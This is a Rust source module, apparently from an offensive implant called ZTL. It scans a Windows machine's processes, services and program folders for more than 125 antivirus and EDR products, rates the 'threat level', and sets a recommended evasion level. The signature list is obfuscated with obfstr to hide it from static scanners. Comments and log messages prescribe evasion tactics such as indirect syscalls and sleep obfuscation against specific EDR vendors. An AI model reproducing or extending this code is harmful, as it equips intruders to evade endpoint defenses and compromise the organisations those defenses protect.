//! EDR/AV Checker Module for ZTL
//!
//! This module detects security products (EDR, AV, SIEM) running on the system.
//! It checks running processes, services, and installed programs to identify
//! security tools that might detect ZTL's activities.
//!
//! ## Features:
//! - Detects 125+ security products
//! - Checks running processes
//! - Checks Windows services
//! - Scans Program Files directories
//! - Provides threat level assessment
//!
//! ## Usage:
//! ```rust
//! use crate::stealth::edr_checker;
//! 
//! let detected = edr_checker::scan_for_security_products();
//! if detected.threat_level >= ThreatLevel::High {
//!     // Use more aggressive evasion
//! }
//! ```
//!
//! ## Reference:
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/EDRChecker

#![cfg(target_os = "windows")]

use std::process::Command;
use std::fs;
use log::{info, warn, debug};
use obfstr::obfstr;

/// Returns EDR/AV/Security product signatures — runtime only via obfstr, invisible to static scanners
fn edr_av_signatures() -> Vec<String> {
    vec![
        obfstr!("activeconsole").to_string(),
        obfstr!("ADA-PreCheck").to_string(),
        obfstr!("ahnlab").to_string(),
        obfstr!("amsi.dll").to_string(),
        obfstr!("anti malware").to_string(),
        obfstr!("anti-malware").to_string(),
        obfstr!("antimalware").to_string(),
        obfstr!("anti virus").to_string(),
        obfstr!("anti-virus").to_string(),
        obfstr!("antivirus").to_string(),
        obfstr!("appsense").to_string(),
        obfstr!("attivo networks").to_string(),
        obfstr!("attivonetworks").to_string(),
        obfstr!("authtap").to_string(),
        obfstr!("avast").to_string(),
        obfstr!("avecto").to_string(),
        obfstr!("bitdefender").to_string(),
        obfstr!("blackberry").to_string(),
        obfstr!("canary").to_string(),
        obfstr!("carbonblack").to_string(),
        obfstr!("carbon black").to_string(),
        obfstr!("cb.exe").to_string(),
        obfstr!("check point").to_string(),
        obfstr!("ciscoamp").to_string(),
        obfstr!("cisco amp").to_string(),
        obfstr!("countercept").to_string(),
        obfstr!("countertack").to_string(),
        obfstr!("cramtray").to_string(),
        obfstr!("crssvc").to_string(),
        obfstr!("crowdstrike").to_string(),
        obfstr!("csagent").to_string(),
        obfstr!("csfalcon").to_string(),
        obfstr!("csshell").to_string(),
        obfstr!("cybereason").to_string(),
        obfstr!("cyclorama").to_string(),
        obfstr!("cylance").to_string(),
        obfstr!("cynet").to_string(),
        obfstr!("cyoptics").to_string(),
        obfstr!("cyupdate").to_string(),
        obfstr!("cyvera").to_string(),
        obfstr!("cyserver").to_string(),
        obfstr!("cytray").to_string(),
        obfstr!("darktrace").to_string(),
        obfstr!("deep instinct").to_string(),
        obfstr!("defendpoint").to_string(),
        obfstr!("defender").to_string(),
        obfstr!("eectrl").to_string(),
        obfstr!("elastic").to_string(),
        obfstr!("endgame").to_string(),
        obfstr!("f-secure").to_string(),
        obfstr!("forcepoint").to_string(),
        obfstr!("fortinet").to_string(),
        obfstr!("fireeye").to_string(),
        obfstr!("groundling").to_string(),
        obfstr!("GRRservic").to_string(),
        obfstr!("harfanglab").to_string(),
        obfstr!("inspector").to_string(),
        obfstr!("ivanti").to_string(),
        obfstr!("juniper networks").to_string(),
        obfstr!("kaspersky").to_string(),
        obfstr!("lacuna").to_string(),
        obfstr!("logrhythm").to_string(),
        obfstr!("malware").to_string(),
        obfstr!("malwarebytes").to_string(),
        obfstr!("mandiant").to_string(),
        obfstr!("mcafee").to_string(),
        obfstr!("morphisec").to_string(),
        obfstr!("msascuil").to_string(),
        obfstr!("msmpeng").to_string(),
        obfstr!("nissrv").to_string(),
        obfstr!("omni").to_string(),
        obfstr!("omniagent").to_string(),
        obfstr!("osquery").to_string(),
        obfstr!("Palo Alto Networks").to_string(),
        obfstr!("pgeposervice").to_string(),
        obfstr!("pgsystemtray").to_string(),
        obfstr!("privilegeguard").to_string(),
        obfstr!("procwall").to_string(),
        obfstr!("protectorservic").to_string(),
        obfstr!("qianxin").to_string(),
        obfstr!("qradar").to_string(),
        obfstr!("qualys").to_string(),
        obfstr!("rapid7").to_string(),
        obfstr!("redcloak").to_string(),
        obfstr!("red canary").to_string(),
        obfstr!("SanerNow").to_string(),
        obfstr!("sangfor").to_string(),
        obfstr!("secureworks").to_string(),
        obfstr!("securityhealthservice").to_string(),
        obfstr!("semlaunchsv").to_string(),
        obfstr!("sentinel").to_string(),
        obfstr!("sentinelone").to_string(),
        obfstr!("sepliveupdat").to_string(),
        obfstr!("sisidsservice").to_string(),
        obfstr!("sisipsservice").to_string(),
        obfstr!("sisipsutil").to_string(),
        obfstr!("smc.exe").to_string(),
        obfstr!("smcgui").to_string(),
        obfstr!("snac64").to_string(),
        obfstr!("somma").to_string(),
        obfstr!("sophos").to_string(),
        obfstr!("splunk").to_string(),
        obfstr!("srtsp").to_string(),
        obfstr!("symantec").to_string(),
        obfstr!("symcorpu").to_string(),
        obfstr!("symefasi").to_string(),
        obfstr!("sysinternal").to_string(),
        obfstr!("sysmon").to_string(),
        obfstr!("tanium").to_string(),
        obfstr!("tda.exe").to_string(),
        obfstr!("tdawork").to_string(),
        obfstr!("tehtris").to_string(),
        obfstr!("threat").to_string(),
        obfstr!("trellix").to_string(),
        obfstr!("tpython").to_string(),
        obfstr!("trend micro").to_string(),
        obfstr!("uptycs").to_string(),
        obfstr!("vectra").to_string(),
        obfstr!("watchguard").to_string(),
        obfstr!("wincollect").to_string(),
        obfstr!("windowssensor").to_string(),
        obfstr!("wireshark").to_string(),
        obfstr!("withsecure").to_string(),
        obfstr!("xagt.exe").to_string(),
        obfstr!("xagtnotif.exe").to_string(),
    ]
}

/// Returns high-priority EDR names — runtime only
fn high_priority_edr() -> Vec<String> {
    vec![
        obfstr!("crowdstrike").to_string(),
        obfstr!("csfalcon").to_string(),
        obfstr!("csagent").to_string(),
        obfstr!("sentinelone").to_string(),
        obfstr!("sentinel").to_string(),
        obfstr!("carbonblack").to_string(),
        obfstr!("cb.exe").to_string(),
        obfstr!("cybereason").to_string(),
        obfstr!("cylance").to_string(),
        obfstr!("tanium").to_string(),
        obfstr!("elastic").to_string(),
        obfstr!("fireeye").to_string(),
        obfstr!("mandiant").to_string(),
        obfstr!("defender").to_string(),
        obfstr!("msmpeng").to_string(),
    ]
}


/// Threat level based on detected security products
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ThreatLevel {
    /// No security products detected
    None = 0,
    /// Basic AV only (Windows Defender)
    Low = 1,
    /// Consumer AV products
    Medium = 2,
    /// Enterprise EDR detected
    High = 3,
    /// Multiple enterprise EDRs or advanced detection
    Critical = 4,
}

/// Information about a detected security product
#[derive(Debug, Clone)]
pub struct DetectedProduct {
    /// Name of the product/process
    pub name: String,
    /// Where it was detected (process, service, directory)
    pub detection_type: DetectionType,
    /// Is this a high-priority EDR?
    pub is_high_priority: bool,
}

/// How the product was detected
#[derive(Debug, Clone, Copy)]
pub enum DetectionType {
    Process,
    Service,
    Directory,
    Driver,
}

/// Results from security product scan
#[derive(Debug, Clone)]
pub struct ScanResults {
    /// List of detected security products
    pub detected: Vec<DetectedProduct>,
    /// Overall threat level
    pub threat_level: ThreatLevel,
    /// Number of high-priority EDRs detected
    pub high_priority_count: usize,
    /// Recommended evasion level (0-10)
    pub recommended_evasion_level: u8,
}

impl ScanResults {
    /// Check if a specific product is detected
    pub fn has_product(&self, name: &str) -> bool {
        let name_lower = name.to_lowercase();
        self.detected.iter().any(|p| p.name.to_lowercase().contains(&name_lower))
    }

    /// Check if CrowdStrike is detected
    pub fn has_crowdstrike(&self) -> bool {
        self.has_product("crowdstrike") || self.has_product("csfalcon") || self.has_product("csagent")
    }

    /// Check if SentinelOne is detected
    pub fn has_sentinelone(&self) -> bool {
        self.has_product("sentinelone") || self.has_product("sentinel")
    }

    /// Check if Windows Defender is detected
    pub fn has_defender(&self) -> bool {
        self.has_product("defender") || self.has_product("msmpeng")
    }

    /// Check if any enterprise EDR is detected
    pub fn has_enterprise_edr(&self) -> bool {
        self.high_priority_count > 0
    }
}

/// Check if a string matches any signature (case-insensitive)
fn matches_signature(text: &str) -> Option<String> {
    let text_lower = text.to_lowercase();
    for sig in edr_av_signatures().iter() {
        if text_lower.contains(&sig.to_lowercase()) {
            return Some(sig.clone());
        }
    }
    None
}

/// Check if detected product is high priority
fn is_high_priority(name: &str) -> bool {
    let name_lower = name.to_lowercase();
    high_priority_edr().iter().any(|hp| name_lower.contains(&hp.to_lowercase()))
}

/// Get running processes — Toolhelp32 API, ZERO child process spawning.
/// WMIC removed: wmic.exe spawn is a tier-1 EDR IOC.
fn get_running_processes() -> Vec<String> {
    use winapi::um::tlhelp32::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
        PROCESSENTRY32W, TH32CS_SNAPPROCESS,
    };
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::shared::minwindef::FALSE;

    let mut results = Vec::new();
    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snapshot == INVALID_HANDLE_VALUE { return results; }
        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        if Process32FirstW(snapshot, &mut entry) != FALSE {
            loop {
                let len = entry.szExeFile.iter().position(|&c| c == 0).unwrap_or(260);
                let name = String::from_utf16_lossy(&entry.szExeFile[..len]);
                if !name.is_empty() { results.push(name); }
                if Process32NextW(snapshot, &mut entry) == FALSE { break; }
            }
        }
        CloseHandle(snapshot);
    }
    results
}

/// Get running services — SCM EnumServicesStatusExW, ZERO process spawning.
fn get_running_services() -> Vec<String> {
    use winapi::um::winsvc::{
        OpenSCManagerW, EnumServicesStatusExW, CloseServiceHandle,
        ENUM_SERVICE_STATUS_PROCESSW,
    };
    use winapi::shared::minwindef::FALSE;

    // Raw constants not all exported by winapi 0.3
    const SC_MANAGER_ENUMERATE_SERVICE: u32 = 0x0004;
    const SERVICE_WIN32: u32 = 0x00000030;
    const SERVICE_ACTIVE: u32 = 0x00000001;
    const SC_ENUM_PROCESS_INFO: u32 = 0;

    let mut results = Vec::new();
    unsafe {
        let scm = OpenSCManagerW(
            std::ptr::null(), std::ptr::null(),
            SC_MANAGER_ENUMERATE_SERVICE,
        );
        if scm.is_null() { return results; }

        let mut needed: u32 = 0;
        let mut returned: u32 = 0;
        let mut resume: u32 = 0;

        // First call — get buffer size
        EnumServicesStatusExW(
            scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_ACTIVE,
            std::ptr::null_mut(), 0, &mut needed, &mut returned,
            &mut resume, std::ptr::null(),
        );

        if needed > 0 {
            let mut buf: Vec<u8> = vec![0u8; needed as usize];
            resume = 0;
            let ok = EnumServicesStatusExW(
                scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_ACTIVE,
                buf.as_mut_ptr(), needed, &mut needed, &mut returned,
                &mut resume, std::ptr::null(),
            );
            if ok != FALSE {
                let stride = std::mem::size_of::<ENUM_SERVICE_STATUS_PROCESSW>();
                for i in 0..returned as usize {
                    let e = &*(buf.as_ptr().add(i * stride)
                        as *const ENUM_SERVICE_STATUS_PROCESSW);
                    if !e.lpServiceName.is_null() {
                        let ptr = e.lpServiceName;
                        let len = (0usize..).find(|&j| *ptr.add(j) == 0).unwrap_or(0);
                        let name = String::from_utf16_lossy(
                            std::slice::from_raw_parts(ptr, len));
                        if !name.is_empty() { results.push(name); }
                    }
                }
            }
        }
        CloseServiceHandle(scm);
    }
    results
}

/// Scan directories for security products
fn scan_directories() -> Vec<(String, String)> {
    let mut found = Vec::new();
    let dirs = [
        "C:\\Program Files",
        "C:\\Program Files (x86)",
        "C:\\ProgramData",
    ];

    for dir in dirs.iter() {
        if let Ok(entries) = fs::read_dir(dir) {
            for entry in entries.flatten() {
                if let Some(name) = entry.file_name().to_str() {
                    if let Some(_sig) = matches_signature(name) {
                        found.push((name.to_string(), dir.to_string()));
                    }
                }
            }
        }
    }

    found
}

/// Main scan function - detects all security products
/// 
/// # Returns
/// `ScanResults` containing all detected products and threat assessment
pub fn scan_for_security_products() -> ScanResults {
    info!("[EDR] Scanning for security products...");
    
    let mut detected: Vec<DetectedProduct> = Vec::new();
    let mut high_priority_count = 0;

    // Scan running processes
    debug!("[EDR] Checking running processes...");
    for proc in get_running_processes() {
        if let Some(sig) = matches_signature(&proc) {
            let is_hp = is_high_priority(sig.as_str());
            if is_hp {
                high_priority_count += 1;
            }
            detected.push(DetectedProduct {
                name: proc.clone(),
                detection_type: DetectionType::Process,
                is_high_priority: is_hp,
            });
            warn!("[EDR] Detected process: {} (signature: {})", proc, sig);
        }
    }

    // Scan running services
    debug!("[EDR] Checking Windows services...");
    for svc in get_running_services() {
        if let Some(sig) = matches_signature(&svc) {
            // Avoid duplicates
            if !detected.iter().any(|d| d.name.to_lowercase() == svc.to_lowercase()) {
                let is_hp = is_high_priority(sig.as_str());
                if is_hp {
                    high_priority_count += 1;
                }
                detected.push(DetectedProduct {
                    name: svc.clone(),
                    detection_type: DetectionType::Service,
                    is_high_priority: is_hp,
                });
                warn!("[EDR] Detected service: {} (signature: {})", svc, sig);
            }
        }
    }

    // Scan directories
    debug!("[EDR] Scanning Program Files directories...");
    for (name, dir) in scan_directories() {
        if !detected.iter().any(|d| d.name.to_lowercase() == name.to_lowercase()) {
            let is_hp = is_high_priority(&name);
            if is_hp {
                high_priority_count += 1;
            }
            detected.push(DetectedProduct {
                name: name.clone(),
                detection_type: DetectionType::Directory,
                is_high_priority: is_hp,
            });
            warn!("[EDR] Detected directory: {} in {}", name, dir);
        }
    }

    // Calculate threat level
    let threat_level = if high_priority_count >= 2 {
        ThreatLevel::Critical
    } else if high_priority_count == 1 {
        ThreatLevel::High
    } else if detected.len() > 3 {
        ThreatLevel::Medium
    } else if detected.len() > 0 {
        ThreatLevel::Low
    } else {
        ThreatLevel::None
    };

    // Calculate recommended evasion level (0-10)
    let recommended_evasion_level = match threat_level {
        ThreatLevel::None => 0,
        ThreatLevel::Low => 3,
        ThreatLevel::Medium => 5,
        ThreatLevel::High => 8,
        ThreatLevel::Critical => 10,
    };

    let results = ScanResults {
        detected,
        threat_level,
        high_priority_count,
        recommended_evasion_level,
    };

    info!("[EDR] Scan complete: {} products detected, threat level: {:?}", 
        results.detected.len(), threat_level);

    results
}

/// Quick check - just returns threat level without full details
pub fn quick_threat_check() -> ThreatLevel {
    scan_for_security_products().threat_level
}

/// Initialize EDR checker and log results
pub fn init() -> ScanResults {
    let results = scan_for_security_products();
    
    match results.threat_level {
        ThreatLevel::None => {
            info!(" [EDR] No security products detected - low risk environment");
        }
        ThreatLevel::Low => {
            info!(" [EDR] Basic AV detected - standard evasion recommended");
        }
        ThreatLevel::Medium => {
            warn!(" [EDR] Multiple AV products detected - enhanced evasion recommended");
        }
        ThreatLevel::High => {
            warn!(" [EDR] Enterprise EDR detected - maximum evasion required");
        }
        ThreatLevel::Critical => {
            warn!(" [EDR] CRITICAL: Multiple enterprise EDRs detected - extreme caution required");
        }
    }

    if results.has_crowdstrike() {
        warn!("[EDR]  CrowdStrike Falcon detected - using indirect syscalls recommended");
    }
    if results.has_sentinelone() {
        warn!("[EDR]  SentinelOne detected - sleep obfuscation recommended");
    }
    
    results
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_matches_signature() {
        assert!(matches_signature("CrowdStrike.exe").is_some());
        assert!(matches_signature("csfalcon").is_some());
        assert!(matches_signature("notepad.exe").is_none());
    }

    #[test]
    fn test_is_high_priority() {
        assert!(is_high_priority("crowdstrike"));
        assert!(is_high_priority("sentinelone"));
        assert!(!is_high_priority("avast"));
    }

    #[test]
    fn test_threat_level_ordering() {
        assert!(ThreatLevel::Critical > ThreatLevel::High);
        assert!(ThreatLevel::High > ThreatLevel::Medium);
        assert!(ThreatLevel::Medium > ThreatLevel::Low);
        assert!(ThreatLevel::Low > ThreatLevel::None);
    }
}
